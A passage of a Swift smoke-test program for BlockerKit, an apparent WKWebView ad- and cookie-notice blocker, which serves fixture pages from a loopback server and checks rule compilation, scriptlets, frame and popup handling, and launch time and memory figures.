// BlockerKit smoke test: headless AppKit + WKWebView against a loopback HTTP server.
//
//   BlockerKitSmoke --support <dir> --resources <Resources/Blocker> [--update]
//
// Prints PASS/FAIL/MEASURE/INFO lines; exits non-zero on any failure. Run it twice
// with the same --support dir to measure first launch and warm launch
// (scripts/blocker-smoke.sh does that). --update also downloads the online lists.
// Diagnostics: --lookup <urls>, --probe <url> <js> (network), --bench-lists <json files>.

import AppKit
import CryptoKit
import BlockerKit
import Darwin
import Network
import WebKit

// BlockerKit's worker process is this executable started with `--blockerkit-worker`.
BlockerWorker.runIfRequested()

// MARK: - Arguments

func argument(_ name: String) -> String? {
    guard let index = CommandLine.arguments.firstIndex(of: name), index + 1 < CommandLine.arguments.count else { return nil }
    return CommandLine.arguments[index + 1]
}

let supportDirectory = URL(fileURLWithPath: argument("--support") ?? NSTemporaryDirectory() + "BlockerKitSmoke", isDirectory: true)
let resourceDirectory = URL(fileURLWithPath: argument("--resources") ?? FileManager.default.currentDirectoryPath + "/Resources/Blocker",
                            isDirectory: true)
let runUpdate = CommandLine.arguments.contains("--update")

// Test-only advanced rules for the loopback hosts. Real-world rules are exercised on
// www.youtube.com, jofogas.hu (Hufilter), hvg.hu / 24.hu (ClamBlock local rules).
let testRules = #"""
127.0.0.1#%#//scriptlet('set-constant', 'blockerKitRedirectProbe', '1')
127.0.0.1#$#.bk-final-ad { display: none !important; }
localhost#%#//scriptlet('set-constant', 'blockerKitFrameProbe', '1')
localhost#$#.bk-frame-ad { display: none !important; }
localhost#?#.bk-frame-ext:contains(Sponsored)
3132372e302e302e31.ancestor.blockerkit#%#//scriptlet('set-constant', 'blockerKitAncestorProbe', '1')
3132372e302e302e31.ancestor.blockerkit,~localhost#%#//scriptlet('set-constant', 'blockerKitAncestorExcluded', '1')
[$path=/ubo-runtime]localhost#%#//scriptlet('ubo:trusted-edit-inbound-object', 'JSON.stringify', '0', '[?.attestationRequest][?.context.client.userAgent*="channel"].context.client[?.clientName=="WEB"]+={"clientScreen":"CHANNEL"}')
[$path=/ubo-runtime]localhost#%#//scriptlet('ubo:trusted-replace-node-text', 'script', '/(\(function serverContract\(\))/', 'window.rewritten = true;$1', 'sedCount', '1', 'excludes', 'MutationObserver', 'condition', '/serverContract/')
"""#

// MARK: - Memory

func footprint() -> (current: Double, peak: Double) {
    var info = task_vm_info_data_t()
    var count = mach_msg_type_number_t(MemoryLayout<task_vm_info_data_t>.size / MemoryLayout<natural_t>.size)
    let result = withUnsafeMutablePointer(to: &info) {
        $0.withMemoryRebound(to: integer_t.self, capacity: Int(count)) {
            task_info(mach_task_self_, task_flavor_t(TASK_VM_INFO), $0, &count)
        }
    }
    guard result == KERN_SUCCESS else { return (0, 0) }
    return (Double(info.phys_footprint) / 1_048_576, Double(info.ledger_phys_footprint_peak) / 1_048_576)
}

// MARK: - Results

@MainActor enum Results { static var failures = 0 }

@MainActor func check(_ condition: Bool, _ name: String, _ detail: @autoclosure () -> String = "") {
    let suffix = detail().isEmpty ? "" : " — \(detail())"
    if condition {
        print("PASS: \(name)\(suffix)")
    } else {
        Results.failures += 1
        print("FAIL: \(name)\(suffix)")
    }
}

func measure(_ label: String, _ value: Double, _ unit: String = "ms") {
    print(String(format: "MEASURE: %@ = %.2f %@", label, value, unit))
}

func elapsedMilliseconds(_ start: ContinuousClock.Instant) -> Double {
    let duration = ContinuousClock.now - start
    return Double(duration.components.seconds) * 1000 + Double(duration.components.attoseconds) / 1e15
}

func sleep(milliseconds: Int) async {
    try? await Task.sleep(for: .milliseconds(milliseconds))
}

// MARK: - Loopback HTTP server

@MainActor
final class LoopbackServer {
    private var listener: NWListener!
    private(set) var port: UInt16 = 0
    private(set) var hits: [String: Int] = [:]
    /// Every request target (path and query) received, oldest first.
    private(set) var targets: [String] = []

    func start() async throws {
        let parameters = NWParameters.tcp
        parameters.requiredInterfaceType = .loopback
        parameters.allowLocalEndpointReuse = true
        // Bound to 127.0.0.1 only: never a firewall "accept incoming connections" prompt.
        parameters.requiredLocalEndpoint = .hostPort(host: "127.0.0.1", port: .any)
        listener = try NWListener(using: parameters)
        listener.newConnectionHandler = { connection in
            MainActor.assumeIsolated { self.handle(connection) }
        }
        await withCheckedContinuation { (continuation: CheckedContinuation<Void, Never>) in
            listener.stateUpdateHandler = { state in
                if case .ready = state { continuation.resume() }
            }
            listener.start(queue: .main)
        }
        listener.stateUpdateHandler = nil
        port = listener.port?.rawValue ?? 0
    }

    func stop() { listener.cancel() }

    private func handle(_ connection: NWConnection) {
        connection.start(queue: .main)
        receive(connection, buffer: Data())
    }

    private func receive(_ connection: NWConnection, buffer: Data) {
        connection.receive(minimumIncompleteLength: 1, maximumLength: 65536) { data, _, complete, error in
            MainActor.assumeIsolated {
                var buffer = buffer
                if let data { buffer.append(data) }
                if let end = buffer.range(of: Data("\r\n\r\n".utf8)) {
                    self.respond(to: String(decoding: buffer[..<end.lowerBound], as: UTF8.self), on: connection)
                } else if complete || error != nil {
                    connection.cancel()
                } else {
                    self.receive(connection, buffer: buffer)
                }
            }
        }
    }

    private func respond(to head: String, on connection: NWConnection) {
        let parts = (head.split(separator: "\r\n").first ?? "").split(separator: " ")
        let target = parts.count > 1 ? String(parts[1]) : "/"
        let path = String(target.split(separator: "?").first ?? "/")
        hits[path, default: 0] += 1
        targets.append(target)
        let (status, headers, body) = route(path)
        var response = "HTTP/1.1 \(status)\r\nContent-Length: \(body.utf8.count)\r\nConnection: close\r\nCache-Control: no-store\r\n"
        for (name, value) in headers { response += "\(name): \(value)\r\n" }
        response += "\r\n" + body
        let send = { connection.send(content: Data(response.utf8), completion: .contentProcessed { _ in connection.cancel() }) }
        // A slow parser-blocking script (anti-flicker: a request blocked before the hiding snippet has run).
        if path == "/slow.js" { DispatchQueue.main.asyncAfter(deadline: .now() + 0.4, execute: send) } else { send() }
    }

    private func route(_ path: String) -> (String, [(String, String)], String) {
        let html = [("Content-Type", "text/html; charset=utf-8")]
        let json = [("Content-Type", "application/json; charset=utf-8"), ("Access-Control-Allow-Origin", "*")]
        switch path {
        case "/native":
            return ("200 OK", html, """
            <!doctype html><html><head><title>native</title></head><body>
            <div class="ad-slot-wrapper" id="ad">advertisement</div><div id="content">content</div>
            <script>window.adLoaded = 'pending';</script>
            <script src="/script/oneAds.js" onerror="window.adLoaded='blocked'" onload="window.adLoaded='loaded'"></script>
            <script>window.probe = window.blockerKitRedirectProbe;</script>
            </body></html>
            """)
        case "/bench":
            // A typical article: 30 images, 4 scripts, 3 stylesheets, ad slots, ~40 KB of text.
            let images = (0..<30).map { "<img src='/asset/i\($0).gif' width=8 height=8>" }.joined()
            let scripts = (0..<4).map { "<script src='/asset/s\($0).js'></script>" }.joined()
            let styles = (0..<3).map { "<link rel=stylesheet href='/asset/c\($0).css'>" }.joined()
            let text = String(repeating: "<p>Lorem ipsum dolor sit amet, consectetur adipiscing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua.</p>", count: 300)
            return ("200 OK", html, "<!doctype html><html><head><title>bench</title>\(styles)</head><body><div class='ad-slot-wrapper'>ad</div><article>\(text)</article>\(images)\(scripts)</body></html>")
        case "/tiny":
            return ("200 OK", html, "<!doctype html><title>tiny</title><p>tiny</p>")
        case "/big":
            // ~3,000 elements with classes and ids, like a news front page.
            let cards = (0..<600).map { "<div class='card c\($0 % 37)' id='card\($0)'><a href='#' class='link'><span class='t'>Headline \($0)</span></a><p class='lead'>Text</p></div>" }.joined()
            return ("200 OK", html, "<!doctype html><title>big</title><main>\(cards)</main>")
        case _ where path.hasPrefix("/asset/"):
            if path.hasSuffix(".gif") { return ("200 OK", [("Content-Type", "image/gif")], "GIF89a") }
            if path.hasSuffix(".css") { return ("200 OK", [("Content-Type", "text/css")], "p { margin: 0 0 1em; }") }
            return ("200 OK", [("Content-Type", "text/javascript")], "window.loaded = (window.loaded || 0) + 1;")
        case "/script/oneAds.js":
            return ("200 OK", [("Content-Type", "text/javascript")], "window.adScriptRan = true;")
        // YouTube's player API, as its page fetches it (any origin may read these fixtures).
        case "/youtubei/v1/player", "/keep-player":
            return ("200 OK", json, #"{"adPlacements":[{"ad":"A"}],"adSlots":["slot"],"playerAds":["paid"],"videoDetails":{"title":"keep"}}"#)
        case "/youtubei/v1/navigation/resolve_url", "/keep-prefetch":
            // A navigation inside YouTube resolves the link and gets the next video's player data with it.
            return ("200 OK", json, #"{"endpoint":{"watchEndpoint":{"unserializedPrefetchData":{"playerResponse":{"adPlacements":[{"ad":"A"}],"adSlots":["slot"],"playerAds":["paid"],"videoDetails":{"title":"keep"}}}}}}"#)
        case "/youtubei/v1/reel/reel_watch_sequence":
            return ("200 OK", json, #"{"entries":[{"command":{"reelWatchEndpoint":{"videoId":"organic"}}},{"command":{"reelWatchEndpoint":{"videoId":"paid","adClientParams":{"isAd":true}}}}]}"#)
        case "/youtubei/v1/get_watch":
            return ("200 OK", json, #"[{"playerResponse":{"adPlacements":[{"ad":"A"}],"adSlots":["slot"],"videoDetails":{"title":"keep"}}},{"watchNextResponse":{}}]"#)
        case "/plain":
            return ("200 OK", html, "<!doctype html><title>plain</title><p>plain</p>")
        case "/ubo-runtime":
            // uBlock Origin's scriptlets that edit what a page sends and rewrite an inline script
            // before it runs (the latter in the isolated world), with uBO's named options.
            return ("200 OK", html, """
            <!doctype html><html><head><title>ubo runtime</title></head><body>
            <script id="contract">(function serverContract() { window.contractRan = true; })();</script>
            <script id="observer">/* MutationObserver */ (function serverContract() { window.excludedRan = true; })();</script>
            <script>
            const sent = JSON.parse(JSON.stringify({ attestationRequest: {}, context: { client: { clientName: 'WEB', userAgent: 'Mozilla/5.0 (Macintosh; channel) AppleWebKit' } } }));
            const plain = JSON.parse(JSON.stringify({ context: { client: { clientName: 'WEB', userAgent: 'Mozilla/5.0 (Macintosh; channel) AppleWebKit' } } }));
            window.result = JSON.stringify({ edit: sent.context.client.clientScreen || null, plain: plain.context.client.clientScreen || null,
              rewritten: window.rewritten === true, ran: window.contractRan === true && window.excludedRan === true,
              excludedUntouched: !document.getElementById('observer').textContent.includes('rewritten') });
            </script></body></html>
            """)
        case "/hiding":
            return ("200 OK", html, hidingPage(frame: nil))
        case "/hiding-frame":
            return ("200 OK", html, hidingPage(frame: "http://127.0.0.1:\(port)/hiding"))
        case "/redirect":
            return ("302 Found", [("Location", "http://127.0.0.1:\(port)/final")], "")
        case "/final":
            return ("200 OK", html, """
            <!doctype html><html><head><title>final</title></head><body>
            <div class="bk-final-ad" id="ad">ad</div><div id="content">content</div>
            <script>window.probe = window.blockerKitRedirectProbe;</script>
            </body></html>
            """)
        case "/parent":
            return ("200 OK", html, """
            <!doctype html><html><head><title>parent</title></head><body>
            <script>window.addEventListener('message', e => { window.frameReport = e.data; });</script>
            <iframe src="http://localhost:\(port)/frame" width="300" height="200"></iframe>
            </body></html>
            """)
        case "/frame":
            return ("200 OK", html, """
            <!doctype html><html><head><title>frame</title></head><body>
            <div class="bk-frame-ad">ad</div><div class="bk-frame-ext">Sponsored</div><div id="content">content</div>
            <script>
            setTimeout(() => {
              const hidden = s => getComputedStyle(document.querySelector(s)).display === 'none';
              parent.postMessage({ probe: window.blockerKitFrameProbe ?? null, ancestor: window.blockerKitAncestorProbe ?? null, excluded: window.blockerKitAncestorExcluded ?? null, adHidden: hidden('.bk-frame-ad'),
                                   extHidden: hidden('.bk-frame-ext'), contentVisible: !hidden('#content') }, '*');
            }, 700);
            </script>
            </body></html>
            """)
        case "/embed-parent":
            // An embedded player (rules at document start, `EmbeddedPlayers`) next to an ordinary frame.
            return ("200 OK", html, """
            <!doctype html><html><head><title>embed parent</title></head><body>
            <script>window.reports = {}; window.addEventListener('message', e => { if (e.data && e.data.frame) window.reports[e.data.frame] = e.data; });</script>
            <iframe src="http://localhost:\(port)/embed/player" width="300" height="200"></iframe>
            <iframe src="http://localhost:\(port)/plain-frame" width="300" height="200"></iframe>
            </body></html>
            """)
        case "/embed/player", "/plain-frame":
            // What the frame's first script sees, and what it sees later.
            return ("200 OK", html, """
            <!doctype html><html><head><script>window.early = window.blockerKitFrameProbe ?? null;</script></head><body>
            <div class="bk-frame-ad">ad</div>
            <script>
            setTimeout(() => parent.postMessage({ frame: location.pathname, early: window.early, late: window.blockerKitFrameProbe ?? null,
              adHidden: getComputedStyle(document.querySelector('.bk-frame-ad')).display === 'none' }, '*'), 700);
            </script></body></html>
            """)
        case "/blank-frames":
            // Same-origin about:srcdoc and script-written about:blank frames inherit 127.0.0.1's rules.
            return ("200 OK", html, """
            <!doctype html><html><head><title>blank frames</title></head><body>
            <script>window.addEventListener('message', e => { if (e.data && e.data.kind) window['report_' + e.data.kind] = e.data; });</script>
            <iframe srcdoc="<div class='bk-final-ad'>ad</div><script>setTimeout(() => parent.postMessage({ kind: 'srcdoc', probe: window.blockerKitRedirectProbe ?? null, hidden: getComputedStyle(document.querySelector('.bk-final-ad')).display === 'none' }, '*'), 700)</script>"></iframe>
            <script>
            const frame = document.createElement('iframe');
            document.body.appendChild(frame);
            frame.contentDocument.body.innerHTML = "<div class='bk-final-ad'>ad</div>";
            setTimeout(() => {
              const w = frame.contentWindow;
              window.report_blank = { probe: w.blockerKitRedirectProbe ?? null,
                                      hidden: w.getComputedStyle(w.document.querySelector('.bk-final-ad')).display === 'none' };
            }, 800);
            </script>
            </body></html>
            """)
        case "/popups":
            return ("200 OK", html, """
            <!doctype html><html><head><title>popups</title></head><body>
            <a id="bad" target="_blank" href="https://greekexternal.com/landing">popup ad</a>
            <a id="good" target="_blank" href="http://localhost:\(port)/popup-page">useful</a>
            <a id="doc" target="_blank" href="http://localhost:\(port)/script/oneAds.js">blocked document</a>
            </body></html>
            """)
        case "/slow.js":
            return ("200 OK", [("Content-Type", "text/javascript")], "window.slow = true;")
        case _ where path.hasPrefix("/stand/") || path.hasPrefix("/param/") || path.hasPrefix("/vendor/") || path.hasPrefix("/other/"):
            return ("200 OK", [("Content-Type", path.hasSuffix(".js") ? "text/javascript" : "text/plain"), ("Access-Control-Allow-Origin", "*")],
                    path.hasSuffix(".js") ? "window.real = (window.real || []).concat('\(path)');" : "ok")
        case "/landing", "/links", "/unsubscribe":
            return ("200 OK", html, "<!doctype html><title>\(path)</title><p>\(path)</p>")
        case "/hop":
            return ("302 Found", [("Location", "http://localhost:\(port)/landing?fbclid=hop&keep=h")], "")
        case "/popup-page":
            return ("200 OK", html, """
            <!doctype html><html><head><title>popup page</title></head><body>
            <div class="bk-frame-ad" id="ad">ad</div><script>window.probe = window.blockerKitFrameProbe ?? null;</script>
            </body></html>
            """)
        default:
            return ("404 Not Found", [("Content-Type", "text/plain")], "not found")
        }
    }

    func resetHits() { hits = [:]; targets = [] }
}

// MARK: - WebView harness (what the app's tab delegate does)

@MainActor
final class Harness: NSObject, WKNavigationDelegate, WKUIDelegate {
    enum Preparation {
        /// What the app does: navigationAction + navigationResponse.
        case both
        /// Only navigationAction (WebKit also asks again for server redirects).
        case actionOnly
        /// Only navigationResponse: proves scripts swapped there reach the new document.
        case responseOnly
        /// Never (diagnostics: no per-site plan).
        case none
    }

    let webView: WKWebView
    var preparation = Preparation.both
    /// Grant WebKit's redirect actions in each navigation, as the app does (`ContentBlocker.prepare(_:for:in:)`).
    var grantsActions = true
    /// Extra lists whose redirect actions are granted (tests with their own lists).
    var extraActionLists: [String] = []
    /// Every rule-list action: (kind, URL), kind `blockedLoad` / `redirected` / `modifiedHeaders`.
    var actions: [(kind: String, url: String)] = []
    var responseCallbacks = 0
    var counterCallbacks = 0
    var blockedURLs: [String] = []
    var deniedPopups: [String] = []
    var popups: [Harness] = []
    var lastError: Error?
    private var finish: CheckedContinuation<Error?, Never>?
    private var finished = false

    /// A tab, or a popup created from WebKit's `configuration` (given its own controller).
    /// `isPrivate`: a private window's tab (session-only per-site choices apply only there).
    init(configuration given: WKWebViewConfiguration? = nil, attachBlocker: Bool = true, isPrivate: Bool = false) {
        let configuration = given ?? WKWebViewConfiguration()
        if given == nil {
            configuration.websiteDataStore = .nonPersistent()
            configuration.preferences.javaScriptCanOpenWindowsAutomatically = true
        } else if attachBlocker {
            // Popups share the opener's controller by default; BlockerKit needs one per tab.
            configuration.userContentController = WKUserContentController()
        }
        ContentBlocker.registerResources(on: configuration)
        if attachBlocker { ContentBlocker.shared.attach(to: configuration.userContentController, isPrivate: isPrivate) }
        webView = WKWebView(frame: NSRect(x: 0, y: 0, width: 1000, height: 800), configuration: configuration)
        super.init()
        webView.navigationDelegate = self
        webView.uiDelegate = self
    }

    func load(_ url: URL) async -> Error? {
        await withCheckedContinuation { continuation in
            finish = continuation
            webView.load(URLRequest(url: url))
        }
    }

    func loadSimulated(_ url: URL, html: String) async -> Error? {
        await withCheckedContinuation { continuation in
            finish = continuation
            webView.loadSimulatedRequest(URLRequest(url: url), responseHTML: html)
        }
    }

    func loadHTML(_ html: String, baseURL: URL) async -> Error? {
        await withCheckedContinuation { continuation in
            finish = continuation
            webView.loadHTMLString(html, baseURL: baseURL)
        }
    }

    /// Waits for a navigation WebKit started on its own (popups).
    func waitForLoad(timeout: Int = 5000) async {
        let start = ContinuousClock.now
        while !finished && elapsedMilliseconds(start) < Double(timeout) { await sleep(milliseconds: 20) }
    }

    func js(_ source: String) async -> Any? {
        try? await webView.evaluateJavaScript(source)
    }

    private func done(_ error: Error?) {
        finished = true
        lastError = error
        finish?.resume(returning: error)
        finish = nil
    }

    func webView(_ webView: WKWebView, decidePolicyFor navigationAction: WKNavigationAction, preferences: WKWebpagePreferences,
                 decisionHandler: @escaping @MainActor (WKNavigationActionPolicy, WKWebpagePreferences) -> Void) {
        if preparation == .both || preparation == .actionOnly { ContentBlocker.shared.prepare(for: navigationAction, in: webView) }
        if grantsActions { ContentBlocker.shared.prepare(preferences, for: navigationAction, in: webView) }
        if !extraActionLists.isEmpty { BlockerData.allowActiveActions(extraActionLists, in: preferences) }
        decisionHandler(.allow, preferences)
    }

    func webView(_ webView: WKWebView, decidePolicyFor navigationResponse: WKNavigationResponse,
                 decisionHandler: @escaping @MainActor (WKNavigationResponsePolicy) -> Void) {
        if navigationResponse.isForMainFrame { responseCallbacks += 1 }
        if preparation == .both || preparation == .responseOnly { ContentBlocker.shared.prepare(for: navigationResponse, in: webView) }
        decisionHandler(.allow)
    }

    func webView(_ webView: WKWebView, didFinish navigation: WKNavigation!) { done(nil) }
    func webView(_ webView: WKWebView, didFail navigation: WKNavigation!, withError error: Error) { done(error) }
    func webView(_ webView: WKWebView, didFailProvisionalNavigation navigation: WKNavigation!, withError error: Error) { done(error) }

    func webView(_ webView: WKWebView, createWebViewWith configuration: WKWebViewConfiguration,
                 for navigationAction: WKNavigationAction, windowFeatures: WKWindowFeatures) -> WKWebView? {
        guard let url = navigationAction.request.url,
              ContentBlocker.shared.shouldAllowPopup(url: url, opener: webView.url) else {
            deniedPopups.append(navigationAction.request.url?.absoluteString ?? "")
            return nil
        }
        let popup = Harness(configuration: configuration)
        popups.append(popup)
        return popup.webView
    }

    /// WebKit's private WKNavigationDelegatePrivate callback, forwarded to BlockerKit.
    @objc(_webView:contentRuleListWithIdentifier:performedAction:forURL:)
    func _webView(_ webView: WKWebView, contentRuleListWithIdentifier identifier: String,
                  performedAction action: NSObject, forURL url: URL) {
        counterCallbacks += 1
        blockedURLs.append(url.absoluteString)
        for kind in ["blockedLoad", "redirected", "modifiedHeaders"] where (action.value(forKey: kind) as? Bool) == true {
            actions.append((kind, url.absoluteString))
        }
        ContentBlocker.shared.webView(webView, contentRuleListWithIdentifier: identifier, performedAction: action, forURL: url)
    }
}

@MainActor
func display(_ harness: Harness, _ selector: String) async -> String {
    await harness.js("(() => { const e = document.querySelector(\(literal(selector))); return e ? getComputedStyle(e).display : 'missing'; })()") as? String ?? "?"
}

func literal(_ text: String) -> String {
    String(decoding: try! JSONSerialization.data(withJSONObject: [text]), as: UTF8.self).dropFirst().dropLast().description
}

// MARK: - Tests

@MainActor
func runSmoke() async {
    let blocker = ContentBlocker.shared
    let cold = !FileManager.default.fileExists(atPath: supportDirectory.appendingPathComponent("BlockerKit").path)
    print("BlockerKit smoke — \(cold ? "FIRST LAUNCH (empty support dir)" : "WARM LAUNCH") — support: \(supportDirectory.path)")
    print("INFO: WKUserContentController _removeUserScript: available = \(WKUserContentController.instancesRespond(to: NSSelectorFromString("_removeUserScript:")))")

    // `--rewrites`: only what is done to a list before WebKit compiles it (seconds, no real lists).
    if CommandLine.arguments.contains("--rewrites") {
        let server = LoopbackServer()
        try? await server.start()
        await checkHidingIndex(server: server)
        await checkHostUnions(server: server)
        return
    }

    // `--bench-lists a.json,b.json`: page-load cost of raw WebKit rule lists alone (diagnostics).
    if let files = argument("--bench-lists") {
        let server = LoopbackServer()
        try? await server.start()
        let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("bench-lists", isDirectory: true))!
        let configuration = WKWebViewConfiguration()
        configuration.websiteDataStore = .nonPersistent()
        for (index, file) in files.split(separator: ",").enumerated() {
            let json = (try? String(contentsOfFile: String(file), encoding: .utf8)) ?? "[]"
            let start = ContinuousClock.now
            if let list = try? await store.compileContentRuleList(forIdentifier: "bench\(index)-\(json.utf8.count)", encodedContentRuleList: json) {
                configuration.userContentController.add(list)
                print("INFO: \(file): compiled in \(Int(elapsedMilliseconds(start))) ms")
            } else { print("FAIL: \(file) does not compile") }
        }
        let plain = WKWebViewConfiguration()
        plain.websiteDataStore = .nonPersistent()
        var with: [Double] = [], without: [Double] = []
        let tabWith = Harness(configuration: configuration, attachBlocker: false), tabWithout = Harness(configuration: plain, attachBlocker: false)
        for round in 0..<30 {
            for listed in [true, false] {
                let start = ContinuousClock.now
                if let page = argument("--bench-simulated") {
                    // A document on an ordinary domain (no `$generichide` exception), no subresources.
                    let html = page == "big"
                        ? "<!doctype html><title>big</title><main>" + (0..<600).map { "<div class='card c\($0 % 37)' id='card\($0)'><a href='#' class='link'><span class='t'>Headline \($0)</span></a><p class='lead'>Text</p></div>" }.joined() + "</main>"
                        : "<!doctype html><title>tiny</title><p>tiny</p>"
                    let harness = listed ? tabWith : tabWithout
                    _ = await harness.loadSimulated(URL(string: "https://www.bench-\(round).example/article")!, html: html)
                } else {
                    _ = await (listed ? tabWith : tabWithout).load(URL(string: "http://localhost:\(server.port)/\(argument("--bench-page") ?? "bench")?\(round)")!)
                }
                if round >= 5 { if listed { with.append(elapsedMilliseconds(start)) } else { without.append(elapsedMilliseconds(start)) } }
            }
        }
        let median = { (values: [Double]) in values.sorted()[values.count / 2] }
        print(String(format: "BENCH: with lists %.1f ms, without %.1f ms, overhead %.1f ms", median(with), median(without), median(with) - median(without)))
        return
    }

    checkUblockSyntax()
    checkListTrust()
    checkDebouncer()
    checkLegacyTriggers()
    checkMethodTriggers()
    checkCookieRefusals()

    // MARK: Scenarios (separate runs with a fresh --support; see scripts/blocker-smoke.sh)
    let scenario = argument("--scenario")
    if scenario == "previous-lists" {
        // A compiled list as an earlier rule set would have left it (same store, other hash).
        let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("BlockerKit/ContentRuleLists", isDirectory: true))!
        _ = try? await store.compileContentRuleList(
            forIdentifier: "blockerkit.g1.000000000000000000000000.m1",
            encodedContentRuleList: #"[{"trigger":{"url-filter":"interim-smoke\\.invalid"},"action":{"type":"block"}}]"#)
    } else if let scenario { plantScenario(scenario) }

    // A test frame that gets its rules at document start, as embedded YouTube players do.
    let embedsAvailable = BlockerData.addEmbeddedPlayer(lookupURL: "http://localhost/embed/kite", patterns: ["*://localhost/embed/*"],
                                                        host: "localhost", pathPrefix: "/embed/")

    // MARK: Start-up
    let before = footprint()
    let started = ContinuousClock.now
    blocker.start(appSupportDirectory: supportDirectory,
                  options: .init(resourceDirectory: resourceDirectory, automaticUpdates: false, additionalAdvancedRules: testRules,
                                 blocksCookieNotices: !CommandLine.arguments.contains("--no-cookies"),
                                 // `--no-worker`: compiles and cache builds in this process (the fallback path).
                                 workerExecutable: CommandLine.arguments.contains("--no-worker") ? nil : Bundle.main.executableURL))
    let startCall = elapsedMilliseconds(started)
    if scenario == "previous-lists" {
        // The planted list of an "earlier rule set" must block while the bundled lists compile.
        let harness = Harness()
        while blocker.metrics.interimListCount == 0, !blocker.isReady { await sleep(milliseconds: 5) }
        let interimAt = elapsedMilliseconds(started)
        _ = await harness.loadHTML("<!doctype html><body><script src='https://interim-smoke.invalid/a.js'></script></body>",
                                   baseURL: URL(string: "https://www.interim-smoke.example/")!)
        await sleep(milliseconds: 200)
        check(!blocker.isReady && blocker.metrics.interimListCount == 1 && harness.blockedURLs == ["https://interim-smoke.invalid/a.js"],
              "previous lists: block while the new rule set compiles", "ready=\(blocker.isReady) interim=\(blocker.metrics.interimListCount) blocked=\(harness.blockedURLs)")
        measure("previous lists in place after start", interimAt)
    }
    await blocker.whenReady()
    let nativeReady = elapsedMilliseconds(started)
    while !blocker.isAdvancedReady && elapsedMilliseconds(started) < 60_000 { await sleep(milliseconds: 1) }
    let advancedReady = elapsedMilliseconds(started)
    let afterReady = footprint()
    let metrics = blocker.metrics
    if CommandLine.arguments.contains("--hold-start") {
        print("HOLD: pid \(getpid())")
        fflush(stdout)
        await sleep(milliseconds: 25_000)
    }

    // `--lookup <url>[,<url>...]`: print the advanced-rule lookup for each URL and stop (diagnostics).
    if let list = argument("--lookup") {
        for text in list.split(separator: ",") {
            guard let url = URL(string: String(text)) else { continue }
            print("LOOKUP \(url.absoluteString): \(blocker.debugLookup(url: url) ?? [:])")
            print("  generic for .ad-slot-wrapper: \(blocker.debugGenericSelectors(url: url, tokens: [".ad-slot-wrapper"]).map { "\($0.count) selectors" } ?? "off")")
            let sizes = blocker.debugPlanSizes(url: url)
            print("  plan: isolated \(sizes.isolated) B, page \(sizes.page) B, ExtendedCss=\(sizes.extendedCss)")
        }
        return
    }

    // `--probe <page URL> <JS>`: load a real page with the blocker and print the JS result (diagnostics, network).
    if let page = argument("--probe").flatMap(URL.init(string:)) {
        let script = CommandLine.arguments.last ?? "document.title"
        let harness = Harness()
        if let name = argument("--app-name") { harness.webView.customUserAgent = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) " + name }
        if CommandLine.arguments.contains("--upgrade") { harness.webView.configuration.upgradeKnownHostsToHTTPS = true }
        let error = await harness.load(page)
        await sleep(milliseconds: Int(argument("--delay") ?? "2000") ?? 2000)
        let value = try? await harness.webView.callAsyncJavaScript(script, arguments: [:], in: nil, contentWorld: .page)
        print("PROBE \(page.absoluteString) error=\(error.map { "\($0)" } ?? "none") blocked=\(harness.blockedURLs.count): \(value ?? "nil")")
        if CommandLine.arguments.contains("--blocked") { harness.blockedURLs.forEach { print("  blocked \($0)") } }
        return
    }

    measure("start() call on the main thread", startCall)
    measure("native lists ready (time-to-ready)", nativeReady)
    measure("  lookUpContentRuleList total", metrics.nativeLookupMilliseconds)
    if metrics.compiledNativeLists > 0 {
        measure("  decompress of the rule JSON (all lists)", metrics.nativeDecompressMilliseconds)
        measure("  WKContentRuleListStore compile (\(metrics.nativeRuleCount) rules)", metrics.nativeCompileMilliseconds)
    }
    measure("advanced engine ready", advancedReady)
    measure("  engine \(metrics.engineBuilt ? "build (parse the advanced rules + serialize)" : "open (binary cache)")", metrics.engineOpenMilliseconds)
    measure("footprint before start", before.current, "MB")
    measure("footprint after ready", afterReady.current, "MB")
    measure("footprint added by BlockerKit start", afterReady.current - before.current, "MB")
    measure("footprint peak during start", afterReady.peak, "MB")
    check(blocker.isReady && blocker.isAdvancedReady, "rules ready",
          "origin=\(metrics.rulesOrigin), lists=\(metrics.nativeListCount), compiled=\(metrics.compiledNativeLists)")
    if let scenario {
        await runScenario(scenario, metrics: metrics)
        print(Results.failures == 0 ? "RESULT: ALL PASS" : "RESULT: \(Results.failures) FAILURE(S)")
        return
    }
    check(cold == (metrics.compiledNativeLists > 0), cold ? "first launch compiled the native list" : "warm launch only looked lists up")
    if cold { measure("starter list ready (network blocking starts)", metrics.starterReadyMilliseconds) }
    check(cold == (metrics.starterReadyMilliseconds > 0) && metrics.starterReadyMilliseconds < max(1, metrics.nativeReadyMilliseconds / 3),
          cold ? "first launch: the starter list blocks long before the lists are in" : "warm launch: no starter list",
          "starter \(Int(metrics.starterReadyMilliseconds)) ms, lists \(Int(metrics.nativeReadyMilliseconds)) ms")
    check(metrics.nativeListCount >= 3 && (metrics.rulesOrigin == "bundled" || !cold), "sharded ads lists + cookie list (\(metrics.rulesOrigin))",
          "lists=\(metrics.nativeListCount) rules=\(metrics.nativeRuleCount)")
    check(metrics.droppedInvalidRules == 0, "bundled lists: WebKit accepted every rule")
    await checkStarterList()   // (after the memory figures: it reads the whole lists)

    // `--ab-generic <url,url…> --ab-candidate <script.js> [--rounds N]`: the generic-hiding script as shipped ("old")
    // against a candidate version of it ("new"), two tabs in one off-screen window (pages `visible`, so they render),
    // loads interleaved in alternating order, muted. Prints one RAW line per load and paired medians.
    if let pages = argument("--ab-generic"), let candidate = argument("--ab-candidate"),
       let source = try? String(contentsOfFile: candidate, encoding: .utf8) {
        ABGeneric.candidate = source
        await abGeneric(pages.split(separator: ",").map(String.init), rounds: Int(argument("--rounds") ?? "10") ?? 10)
        return
    }

    // `--bench-parts`: where a page's blocker cost goes (diagnostics): plain WebKit, the rule
    // lists alone, lists + frame scripts (no per-site plan), everything. Interleaved, same tab each.
    if CommandLine.arguments.contains("--bench-parts") {
        let server = LoopbackServer()
        try? await server.start()
        let plainConfiguration = WKWebViewConfiguration()
        plainConfiguration.websiteDataStore = .nonPersistent()
        let plainTab = Harness(configuration: plainConfiguration, attachBlocker: false)
        let listsTab = Harness()
        listsTab.webView.configuration.userContentController.removeAllUserScripts()
        listsTab.preparation = .none
        let scriptsTab = Harness()
